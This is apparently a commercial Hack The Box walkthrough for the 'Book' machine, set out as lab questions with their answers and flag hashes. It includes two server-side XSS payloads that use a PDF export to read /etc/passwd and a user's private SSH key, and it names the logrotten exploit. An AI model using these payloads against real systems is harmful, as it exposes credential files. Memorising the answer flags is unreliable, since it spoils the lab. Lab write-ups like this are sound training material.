# ⚡ SecLabs Playbook: Book

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Book** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Book` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Book?

* **Observed Evidence / Output:** 2

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the maximum number of characters accepted in an email address at registration on the website?

* **Observed Evidence / Output:** 20

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What is the administrator's email address on the website?

* **Observed Evidence / Output:** admin@book.htb

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What is the relative path to the admin panel on the website?

* **Observed Evidence / Output:** /admin

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What word comes before the string " | Admin Panel" once authenticated as an admin user?

* **Observed Evidence / Output:** Library

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What page on the admin panel allows for exporting Users and Collections in PDF format?

* **Observed Evidence / Output:** collections

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What user has UID 1000 on Book?

* **Observed Evidence / Output:** reader

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

```jsx
<script>
x=new XMLHttpRequest;
x.onload=function(){document.write(this.responseText)};
x.open("GET","file:///etc/passwd");x.send();
</script>
```

> **Assessment Query / Target Milestone:** What is the full path to the reader user's private SSH key?

* **Observed Evidence / Output:** /home/reader/.ssh/id_rsa

```jsx
<script>
x=new XMLHttpRequest;
x.onload=function(){document.write("<pre>"+this.responseText+"</pre>")};
x.open("GET","file:///home/reader/.ssh/id_rsa");x.send();
</script>
```

![step_11.png](./images/step_11.png)

**Submit the flag located in the reader user's home directory.**

* **Observed Evidence / Output:** e406b3e3d246940c6c614e2498bf830d

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** What is the name of the common Linux binary that runs multiple times each minute on Book?

* **Observed Evidence / Output:** logrotate

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

> **Assessment Query / Target Milestone:** What is the full path to the writable log file that is being rotated?

* **Observed Evidence / Output:** /home/reader/backups/access.log

![step_15.png](./images/step_15.png)

> **Assessment Query / Target Milestone:** What is the popular name given to an exploit taking advantage of a race condition in `logrotate` to get arbitrary write (from 2019)?

* **Observed Evidence / Output:** `logrotten`

![step_16.png](./images/step_16.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** bd94aee27c9cf0205b3007da221531a4

![step_17.png](./images/step_17.png)

![step_18.png](./images/step_18.png)

![step_19.png](./images/step_19.png)

![step_20.png](./images/step_20.png)

![step_21.png](./images/step_21.png)

![step_22.png](./images/step_22.png)

[https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/server-side-xss-dynamic-pdf.html?highlight=pdf#popular-pdf-generation](https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/server-side-xss-dynamic-pdf.html?highlight=pdf#popular-pdf-generation)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
